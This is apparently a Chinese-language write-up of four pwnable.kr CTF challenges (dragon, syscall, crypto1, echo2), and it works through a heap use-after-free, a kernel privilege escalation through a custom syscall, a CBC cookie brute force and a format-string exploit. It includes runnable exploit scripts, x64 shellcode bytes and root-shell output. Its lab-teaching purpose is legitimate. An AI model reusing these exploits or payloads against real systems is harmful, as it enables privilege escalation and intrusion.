> I hope he doesn’t get too angry with me :P!
>
> Author : rookiss
>
> ssh [dragon@pwnable.kr](mailto:dragon@pwnable.kr)
> -p2222 (pw: guest)

```console
dragon@ubuntu:~$ checksec ./dragon
[*] '/home/dragon/dragon'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  setvbuf(stdout, nullptr, 2, 0);
  setvbuf(stdin, nullptr, 2, 0);
  puts("Welcome to Dragon Hunter!");
    // 进入游戏
  PlayGame();
  return 0;
}

int PlayGame()
{
  int result; // eax

  while ( 1 )
  {
    while ( 1 )
    {
      puts("Choose Your Hero\n[ 1 ] Priest\n[ 2 ] Knight");
        // 输入值为result
      result = GetChoice();
      if ( result != 1 && result != 2 )
        break;
      FightDragon(result);
    }
    if ( result != 3 )
      break;
      // 没写出来的支线，输入3就能进去。
    SecretLevel();
  }
  return result;
}

int GetChoice()
{
  _DWORD v1[3]; // [esp+1Ch] [ebp-Ch] BYREF
	// 读取一个整数到v1[0]
  __isoc99_scanf("%d", v1);
    // 清除缓冲区，直到没有换行符
  while ( getchar() != 10 )
    ;
  return v1[0];
}

// 游戏函数
void __cdecl FightDragon(int a1)
{
  char v1; // al
  int v2; // [esp+10h] [ebp-18h]
  _DWORD *ptr; // [esp+14h] [ebp-14h]
  _DWORD *v4; // [esp+18h] [ebp-10h]
  void *v5; // [esp+1Ch] [ebp-Ch]

  ptr = malloc(0x10u);
  v4 = malloc(0x10u);
  v1 = Count++;
    // 截断末尾，0就是龙宝，1就是龙母，所以这两只交替生成
  if ( (v1 & 1) != 0 )
  {
      // 注意这里转了字节
      // 龙母80滴血，每轮回4滴血，伤害10
    v4[1] = 1;
    *((_BYTE *)v4 + 8) = 80;
    *((_BYTE *)v4 + 9) = 4;
    v4[3] = 10;
    *v4 = PrintMonsterInfo;
    puts("Mama Dragon Has Appeared!");
  }
  else
  {
      // 龙宝50滴血，伤害30，每轮回5滴血
    v4[1] = 0;
    *((_BYTE *)v4 + 8) = 50;
    *((_BYTE *)v4 + 9) = 5;
    v4[3] = 30;
    *v4 = PrintMonsterInfo;
    puts("Baby Dragon Has Appeared!");
  }
  if ( a1 == 1 )
  {
      // 法师 42滴血，50蓝量
    *ptr = 1;
    ptr[1] = 42;
    ptr[2] = 50;
    ptr[3] = PrintPlayerInfo;
    v2 = PriestAttack((int)ptr, v4);
  }
  else
  {
      // 骑士50滴血
    if ( a1 != 2 )
      return;
    *ptr = 2;
    ptr[1] = 50;
    ptr[2] = 0;
    ptr[3] = PrintPlayerInfo;
    v2 = KnightAttack((int)ptr, v4);
  }
    // 根据不同职业攻击函数的返回值判断
  if ( v2 )
  {
    puts("Well Done Hero! You Killed The Dragon!");
    puts("The World Will Remember You As:");
      // 输入你的名字
    v5 = malloc(0x10u);
    __isoc99_scanf("%16s", v5);
      // 打印龙的名字
    puts("And The Dragon You Have Defeated Was Called:");
      // 相当于v4[0](v4)
      // 调用龙结构体中的函数指针
    ((void (__cdecl *)(_DWORD *))*v4)(v4);
  }
  else
  {
    puts("\nYou Have Been Defeated!");
  }
  free(ptr);
}

int __cdecl PrintMonsterInfo(int a1)
{
    // a1是个结构体指针，第二个属性是区分龙的，也就是a1 + 4
    // 非0是龙母，返回第三个属性
  if ( *(_DWORD *)(a1 + 4) )
    return printf(Str_MamaDragon, *(char *)(a1 + 8));
  else
      // 是龙宝也返回第三个属性
    return printf(Str_BabyDragon, *(char *)(a1 + 8));
}

int __cdecl PrintPlayerInfo(int *a1)
{
  int result; // eax
	// a1也是结构体，第一个属性决定输出内容
    // 1就打印法师的二、三属性
    // 2就打印骑士第二个属性
  if ( *a1 == 1 )
    return printf(Str_Priest, a1[1], a1[2]);
  result = *a1;
  if ( *a1 == 2 )
    return printf(Str_Knight, a1[1]);
  return result;
}

// 法师的攻击函数
int __cdecl PriestAttack(int a1, _DWORD *ptr)
{
  int Choice; // eax

  do
  {
    ((void (__cdecl *)(_DWORD *))*ptr)(ptr);
    (*(void (__cdecl **)(int))(a1 + 12))(a1);
    Choice = GetChoice();
    switch ( Choice )
    {
            // 2技能，清晰术，蓝条回满，被龙打一下，伤害是ptr[3]
            // 龙还能回血，值是ptr+9
            // 说明法师结构体第三属性是蓝条，第二属性是血条
      case 2:
        puts("Clarity! Your Mana Has Been Refreshed");
        *(_DWORD *)(a1 + 8) = 50;
        printf("But The Dragon Deals %d Damage To You!\n", ptr[3]);
        *(_DWORD *)(a1 + 4) -= ptr[3];
        printf("And The Dragon Heals %d HP!\n", *((char *)ptr + 9));
        *((_BYTE *)ptr + 8) += *((_BYTE *)ptr + 9);
        goto LABEL_11;
            // 3技能，圣盾，蓝量大于24触发
            // 消耗25的蓝量，本回合啥也没干，龙还是回血
      case 3:
        if ( *(int *)(a1 + 8) > 24 )
        {
          puts("HolyShield! You Are Temporarily Invincible...");
          printf("But The Dragon Heals %d HP!\n", *((char *)ptr + 9));
          *((_BYTE *)ptr + 8) += *((_BYTE *)ptr + 9);
          *(_DWORD *)(a1 + 8) -= 25;
          goto LABEL_11;
        }
        break;
            // 1技能，蓝量大于9触发
            // 消耗10蓝量，打掉龙20滴血
            // 龙打法师ptr[3]的血量
            // 龙还能回血
      case 1:
        if ( *(int *)(a1 + 8) > 9 )
        {
          printf("Holy Bolt Deals %d Damage To The Dragon!\n", 20);
          *((_BYTE *)ptr + 8) -= 20;
          *(_DWORD *)(a1 + 8) -= 10;
          printf("But The Dragon Deals %d Damage To You!\n", ptr[3]);
          *(_DWORD *)(a1 + 4) -= ptr[3];
          printf("And The Dragon Heals %d HP!\n", *((char *)ptr + 9));
          *((_BYTE *)ptr + 8) += *((_BYTE *)ptr + 9);
          goto LABEL_11;
        }
        break;
      default:
        goto LABEL_11;
    }
    puts("Not Enough MP!");
      //每个会合结束，都会到这个label下面
      // 判断是否有血量，没有就free ptr结构体
LABEL_11:
    if ( *(int *)(a1 + 4) <= 0 )
    {
      free(ptr);
      return 0;
    }
  }
    // 全部执行完，释放龙
  while ( *((char *)ptr + 8) > 0 );
  free(ptr);
  return 1;
}

// 骑士攻击
int __cdecl KnightAttack(int a1, char *ptr)
{
  int Choice; // eax

  do
  {
    (*(void (__cdecl **)(char *))ptr)(ptr);
    (*(void (__cdecl **)(int))(a1 + 12))(a1);
    Choice = GetChoice();
      // 1技能，龙扣20血
      // 骑士扣ptr+3的血量
      // 龙回ptr+9的血
    if ( Choice == 1 )
    {
      printf("Crash Deals %d Damage To The Dragon!\n", 20);
      ptr[8] -= 20;
      printf("But The Dragon Deals %d Damage To You!\n", *((_DWORD *)ptr + 3));
      *(_DWORD *)(a1 + 4) -= *((_DWORD *)ptr + 3);
      printf("And The Dragon Heals %d HP!\n", ptr[9]);
      ptr[8] += ptr[9];
    }
      // 2技能，龙扣40滴血
      // 骑士扣20滴血
      // 龙打骑士ptr+3的血量
      // 龙回ptr+9的血
    else if ( Choice == 2 )
    {
      printf("Frenzy Deals %d Damage To The Dragon!\n", 40);
      ptr[8] -= 40;
      puts("But You Also Lose 20 HP...");
      *(_DWORD *)(a1 + 4) -= 20;
      printf("And The Dragon Deals %d Damage To You!\n", *((_DWORD *)ptr + 3));
      *(_DWORD *)(a1 + 4) -= *((_DWORD *)ptr + 3);
      printf("Plus The Dragon Heals %d HP!\n", ptr[9]);
      ptr[8] += ptr[9];
    }
    if ( *(int *)(a1 + 4) <= 0 )
    {
      free(ptr);
      return 0;
    }
  }
  while ( ptr[8] > 0 );
  free(ptr);
  return 1;
}

unsigned int SecretLevel()
{
  char s1[10]; // [esp+12h] [ebp-16h] BYREF
  unsigned int v2; // [esp+1Ch] [ebp-Ch]

  v2 = __readgsdword(0x14u);
  printf("Welcome to Secret Level!\nInput Password : ");
    // 输入最多十个字符
  __isoc99_scanf("%10s", s1);
    // 必进if分支，因为strcmp相同才返回0，这里绝不相同
  if ( strcmp(s1, "Nice_Try_But_The_Dragons_Won't_Let_You!") )
  {
    puts("Wrong!\n");
    exit(-1);
  }
  system("/bin/sh");
  return __readgsdword(0x14u) ^ v2;
}
```

怎么那么长？好像是堆题

结构体的属性位置和对应关系，有的不是分析出来的，我直接上游戏看数据就可以了，快很多。

这里问题出在赢了之后free掉了龙的结构体ptr（外层循环是v4），但是要求输入名字的时候，又调用了一个v4函数指针。这块代码看ChatGPT：

> v4 是 `_DWORD *`，所以：`*v4`表示取 v4 指向的前4字节，而初始化时：`*v4` = PrintMonsterInfo;所以`*v4` 里面存的是函数地址。然后`(void (__cdecl *)(_DWORD *))`把那个整数强制解释成函数指针。类型是：`void func(_DWORD *)`

问题在于打死龙的时候，龙就被free了，后面又分配了v5：`v5 = malloc(0x10u);`所以这个堆会被v5写入，但是v4仍然指向这里，调用v4指针就会调用v5写入的内容。

怎么跳到这里呢，游戏赢不了的，这里可以看龙的初始化：

```c
  if ( (v1 & 1) != 0 )
  {
    v4[1] = 1;
    *((_BYTE *)v4 + 8) = 80;
    *((_BYTE *)v4 + 9) = 4;
    v4[3] = 10;
    *v4 = PrintMonsterInfo;
    puts("Mama Dragon Has Appeared!");
  }
```

这里的血量是_BYTE，也就占了一个字节，BYTE默认是无符号的。一个字节是8个比特，表示0-255，而后面的攻击函数居然转成整数判断血量：

```c
if ( *(int *)(a1 + 4) <= 0 )
{
  free(ptr);
  return 0;
}
```

这里就变成了有符号整数，最高位是符号位，表示范围就变成了-128 到 127。所以这里可以整数溢出，龙的生命大于127就变负数，就可以赢了，然后输入v5为shell地址。

这里选择血量多，攻击低的龙母，然后用法师3技能一直刷回合，没蓝补蓝，让龙溢出生命。

exp：

```python
from pwn import *

combo = b'1\n1\n1\n1\n3\n3\n2\n3\n3\n2\n3\n3\n2\n3\n3\n2\n'
shell = 0x08048DBF
payload = combo + p32(shell)
io = remote('0',9004)
io.sendline(payload)
io.interactive()
```

flag：`p3ac3_1s_th3_k3y`

### syscall

> I made a new system call for Linux kernel.
> It converts lowercase letters to upper case letters.
> would you like to see the implementation?
>
> FYI: [http://pwnable.kr/bin/syscall.c ↗](http://pwnable.kr/bin/syscall.c)
>
> ssh [syscall@pwnable.kr](mailto:syscall@pwnable.kr)
> -p2222 (pw:guest)

根据描述，这题是要看源码：

```c
// adding a new system call : sys_upper

// 都是内核用的头
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/slab.h>
#include <linux/vmalloc.h>
#include <linux/mm.h>
#include <asm/unistd.h>
#include <asm/page.h>
#include <linux/syscalls.h>

// 自定义了系统调用表地址和序列号
#define SYS_CALL_TABLE		0x8000e348		// manually configure this address!!
#define NR_SYS_UNUSED		223

//Pointers to re-mapped writable pages
unsigned int** sct;

// 定义了一个系统调用函数，功能是小写转大写
// asmlinkage 代表参数用栈传递而不是寄存器
asmlinkage long sys_upper(char *in, char* out){
	int len = strlen(in);
	int i;
	for(i=0; i<len; i++){
		if(in[i]>=0x61 && in[i]<=0x7a){
			out[i] = in[i] - 0x20;
		}
		else{
			out[i] = in[i];
		}
	}
	return 0;
}

// 功能是直接修改系统调用表，把 223 指向自定义函数
// __init：标记函数为"初始化函数"，仅执行1次，模块加载后释放内存
static int __init initmodule(void ){
  // 让指针sct指向系统调用表的内存地址
	sct = (unsigned int**)SYS_CALL_TABLE;
  // 核心：替换系统调用表223号位置的函数指针为自定义的sys_upper
	sct[NR_SYS_UNUSED] = sys_upper;
	printk("sys_upper(number : 223) is added\n");
	return 0;
}

// __exit：标记函数为"卸载函数"，模块卸载时执行
static void __exit exitmodule(void ){
	return;
}

// 内核模块的固定写法：指定加载 / 卸载时执行的函数。
module_init( initmodule );
module_exit( exitmodule );
```

连上去就能看到系统环境是 ARMv7 架构，这里有个问题，卸载模块函数并没有还原系统调用号。

完全不懂怎么攻击，看了一个 wp 说是内核漏洞，我靠误闯天家。

贴一下：[https://h4ck.kr/?p=2535 ↗](https://h4ck.kr/?p=2535)
，根据这个 wp 边查资料边学。

这个转大写函数的俩参数能够自己控制，也就实现了任意地址任意写。

**基础知识**

Linux 有两个世界，用户态和内核态。

普通程序不能：

- 直接读写内核内存
- 修改进程 uid
- 操作硬件
- 随便 mmap 物理内存

但是内核可以，所以通过漏洞让内核替我们执行代码就可以了。这就是 kernel pwn

Linux 每个进程都有`struct cred`，这个结构体保存了进程的身份和权限：`uid、gid、euid、egid、capability……`

内核函数：

```c
struct cred *prepare_kernel_cred(struct task_struct *daemon)
```

作用是创建一个新的 cred，如果参数是 0，那就是生成 root 的 cred，因为`NULL`默认用 kernel/root 身份。

函数：

```c
commit_creds(struct cred *new)
```

作用是把当前进程的 cred 替换掉。

所以许多内核漏洞最后目标就是执行：

```c
commit_creds(prepare_kernel_cred(0));
```

这样等价于创建 root，安装到当前进程，当前进程是 root 权限。

问题在于普通程序不能调用内核符号，所以 kernel pwn 目标不像用户态那样getshell，而是劫持内核控制流，让 CPU 执行上面那个代码。

exp 需要知道内核符号的地址，所以第一步需要先查看符号：

```console
/ $ grep prepare_kernel_cred /proc/kallsyms
8003f924 T prepare_kernel_cred
80447f34 r __ksymtab_prepare_kernel_cred
8044ff8c r __kstrtab_prepare_kernel_cred
/ $ grep commit_creds /proc/kallsyms
8003f56c T commit_creds
8044548c r __ksymtab_commit_creds
8044ffc8 r __kstrtab_commit_creds
```

因为这俩函数只有一个参数，所以要找到只有一个参数的系统调用函数（参数量匹配），是那种能够设置权限的函数，然后把参数设置为`commit creds`和`prepare_kernel_cred`。

这样查：

```console
/ $ cat /usr/include/arm-linux-gnueabihf/asm/unistd.h
...
#define __NR_setfsuid			(__NR_SYSCALL_BASE+138)
#define __NR_setfsgid			(__NR_SYSCALL_BASE+139)
...
```

像 open、read 这种用户函数对应的系统调用函数是 sys_open、sys_read 这种，系统要想知道函数对应哪个系统函数，要去函数指针数组里面找。然后索引就是系统调用号。

setfsuid 的系统调用号为 138，setfsgid 的系统调用号为 139。

所以这样覆盖：

```c
syscall(223, "\x24\xf9\x03\x80", &sct[138]);
syscall(223, "\x6c\xf5\x03\x80", &sct[139]);
```

223 是程序自定义的那个函数，就是吧 input 转大写写到 out 的，input 参数我写的 prepare_kernel_cred 地址，out 写的 sct[138]也就是 sys_call_table里的 setfsuid

由于自定义函数把小写转大写，0x61 到 0x7a 内的减 0x20。所以这里面的 `\x6c`会被减去 0x20变成`\x4c`，所以要在这 0x20 的空间填充 NOP 操作，让他滑到 6c 那里。

ARM 指令里用`mov r3,r3`吧，这个寄存器影响不大，而用 r0，程序会崩。转成机器码是：`0330A0E1`，覆盖代码这样写：

```c
syscall(223, "\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03", 0x8003f54c);
```

Exp：

```c
#include <stdio.h>
#include <unistd.h>
#include <sys/syscall.h>
#define 	SYS_CALL_TABLE	0x8000e348

unsigned int **sct;

int main(){
	sct = (unsigned int**)SYS_CALL_TABLE;

	//mov r3, r3... 32bytes
	syscall(223, "\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03\xe1\xa0\x30\x03", 0x8003f54c);
	//0x8003f924 = prepare_kernel_cred
	syscall(223, "\x24\xf9\x03\x80", &sct[138]);
	//0x8003f56c = commit_creds
	syscall(223, "\x6c\xf5\x03\x80", &sct[139]);

	syscall(139, syscall(138, 0));
	system("/bin/sh");

	return 0;

}
```

编译运行：

```console
/ $ mkdir /tmp/sys
/ $ cd /tmp/sys
/tmp/sys $ vi exp.c
/tmp/sys $ gcc exp.c -o exp
/tmp/sys $ ./exp
/bin/sh: can't access tty; job control turned off
/tmp/sys # cat /root/flag
Must_san1tize_Us3r_p0int3r
```

### crypto1

> Can you break AES128-CBC cipher?
> AES128-CBC should be always safe from cracking.
>
> ssh [crypto1@pwnable.kr](mailto:crypto1@pwnable.kr)
> -p2222 (pw:guest)

看起来是密码学题目，AES 安全不了解。

client.py

```python
#!/usr/bin/python2
from Crypto.Cipher import AES
import base64
import os, sys
import xmlrpclib
rpc = xmlrpclib.ServerProxy("http://localhost:9100/")

BLOCK_SIZE = 16
PADDING = '\x00'
pad = lambda s: s + (BLOCK_SIZE - len(s) % BLOCK_SIZE) * PADDING
EncodeAES = lambda c, s: c.encrypt(pad(s)).encode('hex')
DecodeAES = lambda c, e: c.decrypt(e.decode('hex'))

# server's secrets
key = 'erased'
iv = '\x5c'*BLOCK_SIZE
cookie = 'erased'

# guest / a488ff12949b87e5c93d489c27217486702b179c060399adf36fc3bc1f5425ec
def sanitize(arg):
        for c in arg:
                if c not in '1234567890abcdefghijklmnopqrstuvwxyz-_':
                        return False
        return True

def AES128_CBC(msg):
        cipher = AES.new(key, AES.MODE_CBC, iv)
        return EncodeAES(cipher, msg)

def request_auth(id, pw):
        packet = '{0}-{1}-{2}'.format(id, pw, cookie)
        e_packet = AES128_CBC(packet)
        print 'sending encrypted data ({0})'.format(e_packet)
        sys.stdout.flush()
        return rpc.authenticate(e_packet)

if __name__ == '__main__':
        print '---------------------------------------------------'
        print '-       PWNABLE.KR secure RPC login system        -'
        print '---------------------------------------------------'
        print ''
        print 'Input your ID'
        sys.stdout.flush()
        id = raw_input()
        print 'Input your PW'
        sys.stdout.flush()
        pw = raw_input()

        if sanitize(id) == False or sanitize(pw) == False:
                print 'format error'
                sys.stdout.flush()
                os._exit(0)

        cred = request_auth(id, pw)

        if cred==0 :
                print 'you are not authenticated user'
                sys.stdout.flush()
                os._exit(0)
        if cred==1 :
                print 'hi guest, login as admin'
                sys.stdout.flush()
                os._exit(0)

        print 'hi admin, here is your flag'
        print open('flag').read()
        sys.stdout.flush()
```

server.py

```python
#!/usr/bin/python2
import xmlrpclib, hashlib
from SimpleXMLRPCServer import SimpleXMLRPCServer
from Crypto.Cipher import AES
import os, sys

BLOCK_SIZE = 16
PADDING = '\x00'
pad = lambda s: s + (BLOCK_SIZE - len(s) % BLOCK_SIZE) * PADDING
EncodeAES = lambda c, s: c.encrypt(pad(s)).encode('hex')
DecodeAES = lambda c, e: c.decrypt(e.decode('hex'))

# server's secrets
key = 'erased'
iv = '\x5c'*BLOCK_SIZE
cookie = 'erased'

def AES128_CBC(msg):
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return DecodeAES(cipher, msg).rstrip(PADDING)

def authenticate(e_packet):
    packet = AES128_CBC(e_packet)

    id = packet.split('-')[0]
    pw = packet.split('-')[1]

    if packet.split('-')[2] != cookie:
        return 0
    if hashlib.sha256(id+cookie).hexdigest() == pw and id == 'guest':
        return 1
    if hashlib.sha256(id+cookie).hexdigest() == pw and id == 'admin':
        return 2
    return 0

server = SimpleXMLRPCServer(("localhost", 9100))
print "Listening on port 9100..."
server.register_function(authenticate, "authenticate")
server.serve_forever()
```

不想看，直接去搜 AES128_CBC 反转字节攻击。这个攻击方式我有点印象，之前刷题刷到过：[https://h4cker.zip/2e5f29/#cbc ↗](https://h4cker.zip/2e5f29/#cbc)

当时没做出来，现在认真了解一下吧。

看得好痛苦，[https://www.packetmania.net/2020/12/01/AES-CBC-PaddingOracleAttack/ ↗](https://www.packetmania.net/2020/12/01/AES-CBC-PaddingOracleAttack/)

看了不少文章，原理大致了解了，但是这题还是一知半解，看了 Etenal 的 wp 才恍然大悟：[https://etenal.me/archives/972#C27 ↗](https://etenal.me/archives/972#C27)
，太棒了。

贴一下这个图：

![](./images/02.webp)

后面的区块不会影响前面的，我们只看图里第一个块，控制最后一个字节是 cookie 的第一个字节，然后跟自己猜的比对，就能暴破出来

成功得到cookie首位后，减少一位junk，加入已经得到的首位，就能爆破第二位，如此循环就能得到所有的cookie

这里推荐 Etenal 的 exp：

```python
#!/usr/bin/python3
from pwn import *
import hashlib

context.log_level = 'error'
cookie = ''

for i in range(61, 0, -1):
    try:
        p = remote('0', 9006)
        p.recvuntil(b'ID')
        p.sendline(('-' * i).encode())
        p.recvuntil(b'PW')
        p.sendline(b'')
        ciphertext = p.recvuntil(b')')

        text = ciphertext.decode()[ciphertext.decode().find('(')+1 : ciphertext.decode().find(')')][:128]
        p.close()

        for c in '_abcdefghijklmnopqrstuvwxyz1234567890,./;[]-=<>?:{}+|':
            p = remote('0', 9006)
            p.recvuntil(b'ID')
            p.sendline(('-' * (i+2) + cookie + c).encode())
            p.recvuntil(b'PW')
            p.sendline(b'')
            ciphertext = p.recvuntil(b')')
            guess_text = ciphertext.decode()[ciphertext.decode().find('(')+1 : ciphertext.decode().find(')')][:128]
            p.close()

            if guess_text == text:
                cookie += c
                print(f'cookie={cookie}')
                break
    except:
        break

print(cookie)
print(hashlib.sha256(('admin' + cookie).encode()).hexdigest())
```

运行结果：

```console
……
cookie=t0p_s3cret_s3rver_s1de_s3cret
t0p_s3cret_s3rver_s1de_s3cret
d0bb8ea7a164d11918ff36f781818e386df95048fd4fb182be12f944778a11dc
crypto1@ubuntu:/tmp/cry$ nc 0 9006
---------------------------------------------------
-       PWNABLE.KR secure RPC login system        -
---------------------------------------------------

Input your ID
admin
Input your PW
d0bb8ea7a164d11918ff36f781818e386df95048fd4fb182be12f944778a11dc
sending encrypted data (c3a92c867b2793dba4712becd8fb3d8038f8872602bf90ced03e127e1f63276e42496295ac12fd7a3f5762a1975decf2d9ffeffd1885d968a911bd77c41e1c0e6c68e48f1c872646157bdf186ea43fda923c7bd020ed08aa3e9f8a60fc7d82b83fb93f498798505ce0b355fb3de66fdd)
hi admin, here is your flag
1mplem3nt4t1on_m1stak3_Br3akes_Crypt0
```

### echo2

> Pwn this echo service.
>
> ssh [echo2@pwnable.kr](mailto:echo2@pwnable.kr)
> -p2222 (pw: guest)

```console
echo2@ubuntu:~$ file echo2
echo2: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=4edd53a788f83abbdd5c911fc2a96fd6c5d42897, not stripped
echo2@ubuntu:~$ checksec ./echo2
[*] '/home/echo2/echo2'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    Stripped:   No
echo2@ubuntu:~$ ./echo2
hey, what's your name? : admin

- select echo type -
- 1. : BOF echo
- 2. : FSB echo
- 3. : UAF echo
- 4. : exit
> 1
not supported

- select echo type -
- 1. : BOF echo
- 2. : FSB echo
- 3. : UAF echo
- 4. : exit
> 2
hello admin

goodbye admin

- select echo type -
- 1. : BOF echo
- 2. : FSB echo
- 3. : UAF echo
- 4. : exit
> 3
hello admin

goodbye admin

- select echo type -
- 1. : BOF echo
- 2. : FSB echo
- 3. : UAF echo
- 4. : exit
> 4
Are you sure you want to exit? (y/n)y
bye
```

选单题，居然有栈执行权限，还没有 Canary

反编译：

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _QWORD *v3; // rax
  unsigned int i; // [rsp+Ch] [rbp-24h] BYREF
  _QWORD v6[4]; // [rsp+10h] [rbp-20h] BYREF

  setvbuf(stdout, nullptr, 2, 0);
  setvbuf(stdin, nullptr, 1, 0);
  o = malloc(0x28u);
  *((_QWORD *)o + 3) = greetings;
  *((_QWORD *)o + 4) = byebye;
  printf("hey, what's your name? : ");
  __isoc99_scanf("%24s", v6);
  v3 = o;
  *(_QWORD *)o = v6[0];
  v3[1] = v6[1];
  v3[2] = v6[2];
  id = v6[0];
  getchar();
  func[0] = (__int64)echo1;
  qword_602088 = (__int64)echo2;
  qword_602090 = (__int64)echo3;
  for ( i = 0; i != 121; i = getchar() )
  {
    while ( 1 )
    {
      while ( 1 )
      {
        puts("\n- select echo type -");
        puts("- 1. : BOF echo");
        puts("- 2. : FSB echo");
        puts("- 3. : UAF echo");
        puts("- 4. : exit");
        printf("> ");
        __isoc99_scanf("%d", &i);
        getchar();
        if ( i > 3 )
          break;
        ((void (*)(void))func[i - 1])();
      }
      if ( i == 4 )
        break;
      puts("invalid menu");
    }
    cleanup();
    printf("Are you sure you want to exit? (y/n)");
  }
  puts("bye");
  return 0;
}

__int64 __fastcall greetings(const char *a1)
{
  printf("hello %s\n", a1);
  return 0;
}

__int64 __fastcall byebye(const char *a1)
{
  printf("goodbye %s\n", a1);
  return 0;
}

int echo1()
{
  return puts("not supported");
}

__int64 echo2()
{
  char format[32]; // [rsp+0h] [rbp-20h] BYREF

  (*((void (__fastcall **)(void *))o + 3))(o);
  get_input(format, 32);
  printf(format);
  (*((void (__fastcall **)(void *))o + 4))(o);
  return 0;
}

__int64 echo3()
{
  char *s; // [rsp+8h] [rbp-8h]

  (*((void (__fastcall **)(void *))o + 3))(o);
  s = (char *)malloc(0x20u);
  get_input(s, 32);
  puts(s);
  free(s);
  (*((void (__fastcall **)(void *))o + 4))(o);
  return 0;
}

void cleanup()
{
  free(o);
}
```

逻辑很简单，明显 UAF，输入 4，exit 后执行了 cleanup 函数，它将 o 释放。但是后面按 n，不退出程序，再调用任何一个选项就会调用：

```c
(*((void (__fastcall **)(void *))o + 3))(o);

(*((void (__fastcall **)(void *))o + 4))(o);
```

造成 UAF，而 echo3 有一个 malloc 0x20，这里比 o 的 0x28 小，所以会复用，并且可写。所以最终调用 echo3，写入垃圾字符加 shell 地址到 s 里面，在调用后面的 o(4)的时候，就会调用 s(4)。

所以利用链是：

1. 按 4，执行 cleanup
2. 按 n，不退出程序
3. 按 3，覆写 o 的堆空间
4. 按 1或 2，调用 o

如果连续两次 n 还会 double free，这里echo2 是格式化字符串漏洞，可以打印栈地址。

对于格式化字符串，我觉得 ctf-wiki 写的不好，这里推荐： [CTFer成长日记11：格式化字符串漏洞的原理与利用 ↗](https://zhuanlan.zhihu.com/p/465896542)

调试如下：

```console
输入：AAAAAAAA%p%p%p%p%p%p%p%p%p%p%p
pwndbg>
AAAAAAAA0x6032d10xfbad22880x7ffff7d1ba910x6032ef(nil)0x41414141414141410x70257025702570250x70257025702570250xa7025702570250x7fffffffe7200x400acb
```

可以看到输入的值在第 6 个位置，我一直以为输入`%6$x`就能打印当前字符串的地址，然后根据字符串在栈里的偏移计算 rbp，实际上不是的，这个只能打印字面量的 ASCII，就像 41414141 一样，我们要加长 %p，直到打印出 rbp 或者其他栈上的值，一般是 0x7ffff 开头，上面可以看到是`0x7fffffffe720`，第 10 个。由于题目是 x64，所以前 6 个不需要在意那是寄存器上的值，gdb 里也能看到（输出的上一个调试帧）。后面出现了 0x7ffff 就打印栈：

```console
pwndbg> stack 30
00:0000│ rsp 0x7fffffffe6c0 ◂— 'AAAAAAAA%p%p%p%p%p%p%p%p%p%p%p\n'
01:0008│-018 0x7fffffffe6c8 ◂— '%p%p%p%p%p%p%p%p%p%p%p\n'
02:0010│-010 0x7fffffffe6d0 ◂— '%p%p%p%p%p%p%p\n'
03:0018│-008 0x7fffffffe6d8 ◂— 0xa702570257025 /* '%p%p%p\n' */
04:0020│ rbp 0x7fffffffe6e0 —▸ 0x7fffffffe720 —▸ 0x7fffffffe7c0 —▸ 0x7fffffffe820 ◂— 0
05:0028│+008 0x7fffffffe6e8 —▸ 0x400acb (main+443) ◂— jmp main+248
06:0030│+010 0x7fffffffe6f0 ◂— 0
07:0038│+018 0x7fffffffe6f8 ◂— 0x200000000
08:0040│+020 0x7fffffffe700 ◂— 0x6c6c656873 /* 'shell' */
```

可以看出，存储名字的地方是`0x7fffffffe700`，我们能泄露的地址是`0x7fffffffe720`，所以减去 0x20 即可。

堆复用，我们是调用 echo2 里面的 o(3)，所以往 s 里面填充三个字长垃圾，在第四位填充我们的 shellcode 地址。

对了，这题不能远程，要把脚本放在机器上连接

exp：

```python
from pwn import *

# context.log_level = 'debug'
shellcode = b'\x31\xF6\x56\x48\xBB\x2F\x62\x69\x6E\x2F\x2F\x73\x68\x53\x54\x5F\xF7\xEE\xB0\x3B\x0F\x05'
# io = process('./echo2')
io = remote('0',9011)
io.sendlineafter(b'name? :',shellcode)
io.sendlineafter(b'>',str(2).encode())
io.sendline(b'%10$llx')
io.recvline()
shell_addr = int(io.recvline().strip(), 16) - 0x20
print(hex(shell_addr))
io.sendline(str(4).encode())
io.sendline(b'n')
io.sendline(str(3).encode())
io.sendline(b'A'*24 + p64(shell_addr))
io.sendline('2')
io.interactive()
```

在/tmp/echo2 目录里面发现了一个脚本，也能攻击成功，但是写得好复杂：

```python
from pwn import *
from enum import Enum

LIBC_OFFSET = 0x29d90
JUMP_ADDRESS = 0x400794

class Path(Enum):
    FSB = b"2"
    UAF = b"3"
    FALSE_EXIT = b"4"

# binary = ELF("/home/echo2/echo2")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")

io = remote("0", 9011)

def welcome(name: bytes):
    io.recvuntil(b"hey, what's your name? : ")
    io.sendline(name)

def choose_path(choice: str):
    io.recvuntil(b"> ")
    io.sendline(choice)

def fsb_echo(payload: bytes):
    choose_path(Path.FSB.value)
    io.recvline()
    io.sendline(payload)
    return io.recvline()

def uaf_echo(payload: bytes):
    choose_path(Path.UAF.value)
    io.recvline()
    io.sendline(payload)

def false_exit():
    choose_path(Path.FALSE_EXIT.value)
    io.recvuntil(b"Are you sure you want to exit? (y/n)")
    io.sendline(b"n")

shellcode = b"\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05"
welcome(shellcode)

# Stage 1 -> libc leak
stack_leak = fsb_echo(b"%10$p.%19$p.%20$p.%21$p.%22$p").split(b".")[0].decode()

stack_leak = int(stack_leak, 16)
